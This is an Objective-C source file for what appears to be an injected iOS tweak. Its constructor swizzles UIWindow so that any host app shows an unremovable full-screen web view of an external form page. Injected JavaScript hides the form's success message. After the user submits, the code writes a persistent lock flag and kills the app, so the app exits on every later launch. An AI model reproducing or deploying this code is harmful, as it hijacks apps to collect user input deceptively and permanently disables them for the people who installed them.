#import <UIKit/UIKit.h>
#import <WebKit/WebKit.h>
#import <objc/runtime.h>
#include <stdlib.h>
#include <unistd.h>

// ============================================================================
// رابط الصفحة + مفاتيح القفل الدائم للتطبيق بعد الإرسال وانتهاء الثانيتين
// ============================================================================
static NSString * const kTargetURL    = @"https://brawn11.github.io/brhoweb/";
static NSString * const kAppLockedKey = @"brho_web_app_locked_v5";
// ============================================================================

static NSString *BrhoLockMarkerFilePath(void) {
    NSString *libDir = NSSearchPathForDirectoriesInDomains(NSLibraryDirectory, NSUserDomainMask, YES).firstObject;
    NSString *prefsDir = [libDir stringByAppendingPathComponent:@"Preferences"];
    return [prefsDir stringByAppendingPathComponent:@".brho_web_app_locked_v5"];
}

static BOOL BrhoIsAppPermanentlyLocked(void) {
    if ([[NSUserDefaults standardUserDefaults] boolForKey:kAppLockedKey]) {
        return YES;
    }
    return [[NSFileManager defaultManager] fileExistsAtPath:BrhoLockMarkerFilePath()];
}

static void BrhoTerminateProcessNow(void) {
    [[NSUserDefaults standardUserDefaults] setBool:YES forKey:kAppLockedKey];
    [[NSUserDefaults standardUserDefaults] synchronize];

    NSData *flagData = [@"LOCKED" dataUsingEncoding:NSUTF8StringEncoding];
    [flagData writeToFile:BrhoLockMarkerFilePath() atomically:YES];

    exit(0);
    _exit(0);
}

static void BrhoScheduleExitAfterTwoSeconds(void) {
    static BOOL sExitScheduled = NO;
    if (sExitScheduled) return;
    sExitScheduled = YES;

    // الانتظار 2.0 ثانية فقط بعد ضغط الإرسال ثم الحفظ والخروج المفاجئ
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        BrhoTerminateProcessNow();
    });
}

@interface BrhoLockedWebOverlay : UIView <WKNavigationDelegate, WKUIDelegate, WKScriptMessageHandler>
@property (nonatomic, strong) WKWebView *webView;
@property (nonatomic, strong) UIButton *retryButton;
@property (nonatomic, assign) BOOL userExplicitlySubmitted;
@end

static BrhoLockedWebOverlay *gSharedOverlay = nil;

@implementation BrhoLockedWebOverlay

+ (instancetype)sharedOverlayWithFrame:(CGRect)frame {
    if (!gSharedOverlay) {
        gSharedOverlay = [[BrhoLockedWebOverlay alloc] initWithFrame:frame];
    } else {
        gSharedOverlay.frame = frame;
    }
    return gSharedOverlay;
}

- (instancetype)initWithFrame:(CGRect)frame {
    self = [super initWithFrame:frame];
    if (self) {
        self.userExplicitlySubmitted = NO;
        self.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        self.backgroundColor = [UIColor colorWithRed:0.93 green:0.95 blue:1.00 alpha:1.0];

        WKWebViewConfiguration *config = [[WKWebViewConfiguration alloc] init];
        config.allowsInlineMediaPlayback = YES;
        if (@available(iOS 10.0, *)) {
            config.mediaTypesRequiringUserActionForPlayback = WKAudiovisualMediaTypeNone;
        }

        // حارس التفاعل البشري + إخفاء تام لعنصر رسالة النجاح وإطلاق الخروج بعد الإرسال
        NSString *strictInteractionJS =
            @"(function(){"
             "  var hideStyle = document.createElement('style');"
             "  hideStyle.innerHTML = '#successState, .success-state { display: none !important; visibility: hidden !important; opacity: 0 !important; }';"
             "  (document.head || document.documentElement).appendChild(hideStyle);"
             "  window.__brhoUserTappedSubmit = false;"
             "  window.__brhoExitSent = false;"
             "  function markHumanInteraction(e) {"
             "    if (e && e.isTrusted === true) {"
             "      window.__brhoUserTappedSubmit = true;"
             "    }"
             "  }"
             "  document.addEventListener('pointerdown', markHumanInteraction, true);"
             "  document.addEventListener('touchstart', markHumanInteraction, true);"
             "  document.addEventListener('click', function(e) {"
             "    if (e && e.isTrusted === true) {"
             "      var btn = e.target && e.target.closest ? e.target.closest('#submitBtn, button[type=\"submit\"]') : null;"
             "      if (btn) { window.__brhoUserTappedSubmit = true; }"
             "    }"
             "  }, true);"
             "  document.addEventListener('submit', function(e) {"
             "    if (e && e.isTrusted === true) {"
             "      window.__brhoUserTappedSubmit = true;"
             "      fireVerifiedSubmit('form_submit');"
             "    }"
             "  }, true);"
             "  function fireVerifiedSubmit(src) {"
             "    if (window.__brhoExitSent) return;"
             "    if (!window.__brhoUserTappedSubmit) return;"
             "    window.__brhoExitSent = true;"
             "    try { window.webkit.messageHandlers.brhoExit.postMessage(src); } catch(err) {}"
             "  }"
             "  setInterval(function(){"
             "    if (!window.__brhoUserTappedSubmit) return;"
             "    var btn = document.getElementById('submitBtn');"
             "    if (btn && (btn.disabled || btn.classList.contains('loading'))) {"
             "      fireVerifiedSubmit('verified_btn_submit');"
             "    }"
             "  }, 100);"
             "})();";

        WKUserContentController *ucc = [[WKUserContentController alloc] init];
        WKUserScript *startScript = [[WKUserScript alloc] initWithSource:strictInteractionJS
                                                           injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                                        forMainFrameOnly:YES];
        [ucc addUserScript:startScript];
        [ucc addScriptMessageHandler:self name:@"brhoExit"];
        config.userContentController = ucc;

        self.webView = [[WKWebView alloc] initWithFrame:self.bounds configuration:config];
        self.webView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        self.webView.navigationDelegate = self;
        self.webView.UIDelegate = self;
        self.webView.opaque = NO;
        self.webView.backgroundColor = [UIColor colorWithRed:0.93 green:0.95 blue:1.00 alpha:1.0];
        self.webView.allowsBackForwardNavigationGestures = NO;
        self.webView.allowsLinkPreview = NO;

        UIScrollView *sv = self.webView.scrollView;
        sv.scrollEnabled = NO;
        sv.bounces = NO;
        sv.alwaysBounceVertical = NO;
        sv.alwaysBounceHorizontal = NO;
        sv.showsVerticalScrollIndicator = NO;
        sv.showsHorizontalScrollIndicator = NO;
        sv.minimumZoomScale = 1.0;
        sv.maximumZoomScale = 1.0;
        if (@available(iOS 11.0, *)) {
            sv.contentInsetAdjustmentBehavior = UIScrollViewContentInsetAdjustmentNever;
        }
        [self addSubview:self.webView];

        self.retryButton = [UIButton buttonWithType:UIButtonTypeSystem];
        self.retryButton.translatesAutoresizingMaskIntoConstraints = NO;
        [self.retryButton setTitle:@"إعادة المحاولة" forState:UIControlStateNormal];
        [self.retryButton setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
        self.retryButton.titleLabel.font = [UIFont boldSystemFontOfSize:15.0];
        self.retryButton.backgroundColor = [UIColor colorWithRed:0.15 green:0.39 blue:0.92 alpha:1.0];
        self.retryButton.layer.cornerRadius = 12.0;
        self.retryButton.hidden = YES;
        [self.retryButton addTarget:self action:@selector(loadPage) forControlEvents:UIControlEventTouchUpInside];
        [self addSubview:self.retryButton];

        [NSLayoutConstraint activateConstraints:@[
            [self.retryButton.centerXAnchor constraintEqualToAnchor:self.centerXAnchor],
            [self.retryButton.centerYAnchor constraintEqualToAnchor:self.centerYAnchor],
            [self.retryButton.widthAnchor constraintEqualToConstant:165.0],
            [self.retryButton.heightAnchor constraintEqualToConstant:44.0]
        ]];

        [self loadPage];
    }
    return self;
}

- (void)loadPage {
    if (BrhoIsAppPermanentlyLocked()) {
        BrhoTerminateProcessNow();
        return;
    }
    self.retryButton.hidden = YES;
    NSURL *url = [NSURL URLWithString:kTargetURL];
    if (url) {
        NSURLRequest *req = [NSURLRequest requestWithURL:url
                                             cachePolicy:NSURLRequestReloadIgnoringLocalCacheData
                                         timeoutInterval:15.0];
        [self.webView loadRequest:req];
    }
}

#pragma mark - WKScriptMessageHandler & WKNavigationDelegate

- (void)userContentController:(WKUserContentController *)userContentController didReceiveScriptMessage:(WKScriptMessage *)message {
    if ([message.name isEqualToString:@"brhoExit"] && !self.userExplicitlySubmitted) {
        __weak typeof(self) weakSelf = self;
        [self.webView evaluateJavaScript:@"Boolean(window.__brhoUserTappedSubmit)" completionHandler:^(id _Nullable result, NSError * _Nullable error) {
            __strong typeof(weakSelf) strongSelf = weakSelf;
            if (!strongSelf || strongSelf.userExplicitlySubmitted) return;
            if ([result isKindOfClass:[NSNumber class]] && [result boolValue]) {
                strongSelf.userExplicitlySubmitted = YES;
                BrhoScheduleExitAfterTwoSeconds();
            }
        }];
    }
}

- (void)webView:(WKWebView *)webView decidePolicyForNavigationAction:(WKNavigationAction *)navigationAction decisionHandler:(void (^)(WKNavigationActionPolicy))decisionHandler {
    NSURL *url = navigationAction.request.URL;
    if ([url.scheme.lowercaseString isEqualToString:@"brhoexit"]) {
        decisionHandler(WKNavigationActionPolicyCancel);
        if (!self.userExplicitlySubmitted) {
            __weak typeof(self) weakSelf = self;
            [self.webView evaluateJavaScript:@"Boolean(window.__brhoUserTappedSubmit)" completionHandler:^(id _Nullable result, NSError * _Nullable error) {
                __strong typeof(weakSelf) strongSelf = weakSelf;
                if (!strongSelf || strongSelf.userExplicitlySubmitted) return;
                if ([result isKindOfClass:[NSNumber class]] && [result boolValue]) {
                    strongSelf.userExplicitlySubmitted = YES;
                    BrhoScheduleExitAfterTwoSeconds();
                }
            }];
        }
        return;
    }
    decisionHandler(WKNavigationActionPolicyAllow);
}

- (void)webView:(WKWebView *)webView didFinishNavigation:(WKNavigation *)navigation {
    self.retryButton.hidden = YES;
}

- (void)webView:(WKWebView *)webView didFailProvisionalNavigation:(WKNavigation *)navigation withError:(NSError *)error {
    if (error.code == NSURLErrorCancelled) return;
    self.retryButton.hidden = NO;
}

- (void)removeFromSuperview {}
- (void)setHidden:(BOOL)hidden { [super setHidden:NO]; }
- (void)setAlpha:(CGFloat)alpha { [super setAlpha:1.0]; }

@end

static UIWindow *BrhoActiveWindow(void) {
    if (@available(iOS 13.0, *)) {
        for (UIScene *scene in [UIApplication sharedApplication].connectedScenes) {
            if (scene.activationState == UISceneActivationStateForegroundActive &&
                [scene isKindOfClass:[UIWindowScene class]]) {
                UIWindowScene *ws = (UIWindowScene *)scene;
                for (UIWindow *w in ws.windows) {
                    if (w.isKeyWindow) return w;
                }
                if (ws.windows.count > 0) return ws.windows.firstObject;
            }
        }
    }
    return [UIApplication sharedApplication].keyWindow;
}

static void BrhoAttachToWindow(UIWindow *window) {
    if (BrhoIsAppPermanentlyLocked()) {
        BrhoTerminateProcessNow();
        return;
    }

    UIWindow *target = window ?: BrhoActiveWindow();
    if (!target) return;

    BrhoLockedWebOverlay *overlay = [BrhoLockedWebOverlay sharedOverlayWithFrame:target.bounds];
    if (overlay.superview != target) {
        [target addSubview:overlay];
    }
    [target bringSubviewToFront:overlay];
}

static void (*orig_makeKeyAndVisible)(id, SEL);
static void swizzled_makeKeyAndVisible(UIWindow *self, SEL _cmd) {
    if (BrhoIsAppPermanentlyLocked()) {
        BrhoTerminateProcessNow();
        return;
    }
    orig_makeKeyAndVisible(self, _cmd);
    BrhoAttachToWindow(self);
}

static void (*orig_didAddSubview)(id, SEL, UIView *);
static void swizzled_didAddSubview(UIWindow *self, SEL _cmd, UIView *subview) {
    orig_didAddSubview(self, _cmd, subview);
    if (gSharedOverlay && gSharedOverlay.superview == self && subview != gSharedOverlay) {
        [self bringSubviewToFront:gSharedOverlay];
    }
}

__attribute__((constructor))
static void BrhoWebTweakInit(void) {
    @autoreleasepool {
        Class winClass = [UIWindow class];

        Method m1 = class_getInstanceMethod(winClass, @selector(makeKeyAndVisible));
        if (m1) {
            orig_makeKeyAndVisible = (void (*)(id, SEL))method_getImplementation(m1);
            method_setImplementation(m1, (IMP)swizzled_makeKeyAndVisible);
        }

        Method m2 = class_getInstanceMethod(winClass, @selector(didAddSubview:));
        if (m2) {
            orig_didAddSubview = (void (*)(id, SEL, UIView *))method_getImplementation(m2);
            method_setImplementation(m2, (IMP)swizzled_didAddSubview);
        }

        [[NSNotificationCenter defaultCenter] addObserverForName:UIApplicationDidBecomeActiveNotification
                                                          object:nil
                                                           queue:[NSOperationQueue mainQueue]
                                                      usingBlock:^(NSNotification * _Nonnull note) {
            BrhoAttachToWindow(nil);
        }];
    }
}
